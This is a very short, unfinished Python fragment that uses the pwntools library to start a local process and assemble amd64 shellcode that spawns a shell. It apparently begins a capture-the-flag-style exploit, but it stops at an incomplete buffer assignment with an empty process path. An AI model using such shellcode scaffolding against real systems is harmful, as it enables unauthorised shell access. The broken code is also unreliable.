from pwn import *
context(log_level = 'debug')

q = process("")
shell_ = asm(shellcraft.amd64.sh())
buff = 

